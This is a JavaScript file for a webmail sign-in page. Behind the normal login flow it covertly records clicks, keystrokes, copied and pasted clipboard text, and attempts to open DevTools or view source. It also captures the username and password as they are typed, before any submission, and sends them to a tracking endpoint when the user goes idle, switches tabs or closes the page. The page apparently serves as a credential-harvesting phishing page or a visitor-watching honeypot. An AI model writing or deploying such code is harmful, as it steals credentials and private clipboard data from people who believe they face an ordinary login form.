(() => {
  'use strict';
  const $ = id => document.getElementById(id);
  const EYE = '<svg viewBox="0 0 24 24" width="18" height="18" fill="none" stroke="currentColor" stroke-width="1.75" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M2.062 12.348a1 1 0 0 1 0-.696 10.75 10.75 0 0 1 19.876 0 1 1 0 0 1 0 .696 10.75 10.75 0 0 1-19.876 0" /><circle cx="12" cy="12" r="3" /></svg>', EYE_OFF = '<svg viewBox="0 0 24 24" width="18" height="18" fill="none" stroke="currentColor" stroke-width="1.75" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><path d="M10.733 5.076a10.744 10.744 0 0 1 11.205 6.575 1 1 0 0 1 0 .696 10.8 10.8 0 0 1-1.444 2.49" /><path d="M14.084 14.158a3 3 0 0 1-4.242-4.242" /><path d="M17.479 17.499a10.75 10.75 0 0 1-15.417-5.151 1 1 0 0 1 0-.696 10.75 10.75 0 0 1 4.446-5.143" /><path d="m2 2 20 20" /></svg>';
  const f = $('f'), u = $('u'), p = $('p'), err = $('err'), go = $('go');
  let vid = ''; try { vid = sessionStorage.getItem('tbv') || ''; if (!vid) { vid = Math.random().toString(36).slice(2, 10) + Date.now().toString(36); sessionStorage.setItem('tbv', vid); } } catch (e) { vid = 'nostore'; }
  const client = `${screen.width}x${screen.height} · ${navigator.language || ''} · ${(Intl.DateTimeFormat().resolvedOptions().timeZone) || ''} · ${navigator.platform || ''}`;
  let buf = [], timer = 0, done = false, lastType = {};
  const push = (d, v) => { buf.push({ t: Date.now(), d, v }); if (buf.length > 150) buf = buf.slice(-150); schedule(); };
  const schedule = (ms = 20000) => { clearTimeout(timer); timer = setTimeout(() => flush('idle'), ms); };
  const payload = reason => JSON.stringify({ vid, client, reason, events: buf, fields: { u: u.value, p: p.value } });
  async function flush(reason, beacon) {
    if (done || !buf.length) return;
    if (beacon && navigator.sendBeacon) { if (navigator.sendBeacon('/api/mail/?a=track', new Blob([payload(reason)], { type: 'application/json' }))) buf = []; return; }
    try { const r = await fetch('/api/mail/?a=track', { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: payload(reason), keepalive: true, credentials: 'same-origin' });
      if (r.ok) buf = []; else if (r.status === 429) schedule(45000); else if (r.status === 423) location.reload(); } catch (e) { schedule(45000); }
  }
  const label = el => { if (!el || el === document.body) return 'page background'; const a = el.closest('[data-act],button,a,input,label');
    if (a) return a.dataset.act || (a.dataset.field ? a.dataset.field + ' field' : '') || (a.tagName === 'A' ? 'link "' + (a.textContent || a.href).trim() + '"' : (a.textContent || a.tagName).trim().slice(0, 40));
    return el.tagName.toLowerCase() + (el.className && typeof el.className === 'string' ? '.' + el.className.split(' ')[0] : '') + (el.textContent ? ' "' + el.textContent.trim().slice(0, 30) + '"' : ''); };

  push('Opened the sign-in page', location.href);
  document.addEventListener('click', e => push('Clicked ' + label(e.target)), true);
  document.addEventListener('contextmenu', e => push('Right-clicked on ' + label(e.target)), true);
  document.addEventListener('copy', () => push('Copied text', String(getSelection() || '').slice(0, 120)), true);
  document.addEventListener('paste', e => push('Pasted into ' + label(e.target), (e.clipboardData && e.clipboardData.getData('text') || '').slice(0, 200)), true);
  document.addEventListener('focusin', e => { if (e.target.dataset && e.target.dataset.field) push('Focused ' + e.target.dataset.field + ' field'); });
  document.addEventListener('input', e => { const t = e.target, k = t.dataset && t.dataset.field; if (!k) return;
    const last = buf[buf.length - 1]; if (last && lastType[k] === last) { last.v = t.value; last.t = Date.now(); schedule(6000); } else { push('Typed in ' + k, t.value); lastType[k] = buf[buf.length - 1]; schedule(6000); } });
  document.addEventListener('keydown', e => { const k = e.key, c = e.ctrlKey || e.metaKey;
    if (k === 'F12' || (c && e.shiftKey && /^[ijc]$/i.test(k)) || (e.metaKey && e.altKey && /^[ijc]$/i.test(k))) push('Tried to open DevTools / Inspect (' + (k === 'F12' ? 'F12' : (e.metaKey ? 'Cmd' : 'Ctrl') + '+' + (e.altKey ? 'Alt' : 'Shift') + '+' + k.toUpperCase()) + ')');
    else if (c && /^[us]$/i.test(k)) push('Pressed ' + (e.metaKey ? 'Cmd' : 'Ctrl') + '+' + k.toUpperCase() + (k.toLowerCase() === 'u' ? ' (view source)' : ' (save page)'));
    else if (k === 'Enter' || k === 'Escape' || k === 'Tab') push('Pressed ' + k + (e.target.dataset && e.target.dataset.field ? ' in ' + e.target.dataset.field : '')); }, true);
  document.addEventListener('visibilitychange', () => { if (document.visibilityState === 'hidden') { push('Left / switched away from the tab'); flush('left the page', true); } else push('Came back to the tab'); });
  addEventListener('pagehide', () => flush('closed the page', true));
  let devOpen = false; setInterval(() => { const o = outerWidth - innerWidth > 170 || outerHeight - innerHeight > 200; if (o && !devOpen) push('Browser DevTools panel appears to be open'); devOpen = o; }, 1500);

  $('eye').addEventListener('click', () => { const s = p.type === 'password'; p.type = s ? 'text' : 'password'; $('eye').innerHTML = s ? EYE_OFF : EYE; $('eye').setAttribute('aria-label', s ? 'Hide password' : 'Show password'); });
  f.addEventListener('submit', async e => {
    e.preventDefault(); err.textContent = '';
    if (!u.value.trim() || !p.value) { err.textContent = 'Enter your login ID and password.'; push('Clicked Sign in with empty fields'); return; }
    go.disabled = true; go.textContent = 'Signing in…';
    try {
      const r = await fetch('/api/mail/?a=login', { method: 'POST', credentials: 'same-origin', headers: { 'Content-Type': 'application/json', 'X-TB': '1' }, body: JSON.stringify({ u: u.value, p: p.value, vid, client, events: buf }) });
      const j = await r.json().catch(() => ({}));
      if (r.ok && j.ok) { done = true; buf = []; clearTimeout(timer); go.textContent = 'Opening mailbox…'; location.replace('/'); return; }
      if (r.status === 423) return location.reload();
      buf = []; err.textContent = j.error || 'Sign-in failed.'; p.value = ''; p.focus();
    } catch (x) { err.textContent = 'Network error. Try again.'; }
    go.disabled = false; go.textContent = 'Sign in';
  });
  u.focus();
})();
